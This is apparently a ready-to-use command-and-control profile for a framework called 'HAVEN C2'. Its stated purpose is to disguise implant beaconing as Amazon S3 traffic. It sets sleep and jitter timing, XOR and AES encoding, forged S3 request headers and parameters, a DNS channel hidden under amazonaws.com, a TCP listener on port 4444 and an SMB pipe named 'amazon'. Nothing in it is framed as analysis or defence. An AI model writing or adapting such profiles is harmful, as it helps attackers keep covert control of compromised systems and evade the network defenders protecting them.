# HAVEN C2 — Amazon AWS Profile
# Mimics AWS S3 traffic for stealth

set user_agent "Mozilla/5.0 (compatible; AWS-S3; +http://aws.amazon.com/s3/)";
set sleep 120;
set jitter 20;
set encryption "aes";
set xor_key 0xBB;
set base64_url_safe true;
set http_get_uri "/s3/";
set http_post_uri "/s3/";
set metadata_prepend "A";
set metadata_append "Z";

http-get {
    header "Host" "s3.amazonaws.com";
    header "Accept" "*/*";
    header "Accept-Encoding" "identity";
    header "Connection" "keep-alive";
    header "X-Amz-Date" "20240101T000000Z";
    parameter "AWSAccessKeyId" "AKIAXXXXXXXXXXXXXXXX";
    parameter "Signature" "XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX";
    parameter "Expires" "86400";
}

http-post {
    header "Host" "s3.amazonaws.com";
    header "Content-Type" "application/octet-stream";
    header "Accept" "*/*";
    header "Accept-Encoding" "identity";
    header "Connection" "keep-alive";
    header "X-Amz-Date" "20240101T000000Z";
    parameter "AWSAccessKeyId" "AKIAXXXXXXXXXXXXXXXX";
    parameter "Signature" "XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX";
    parameter "Expires" "86400";
}

metadata {
    prepend "A";
    append "Z";
    xor 0xBB;
    base64 true;
    mask 0;
}

dns {
    domain "amazonaws.com";
    subdomain "s3";
    record_types ["TXT", "A"];
}

tcp {
    port 4444;
}

smb {
    pipe "amazon";
}
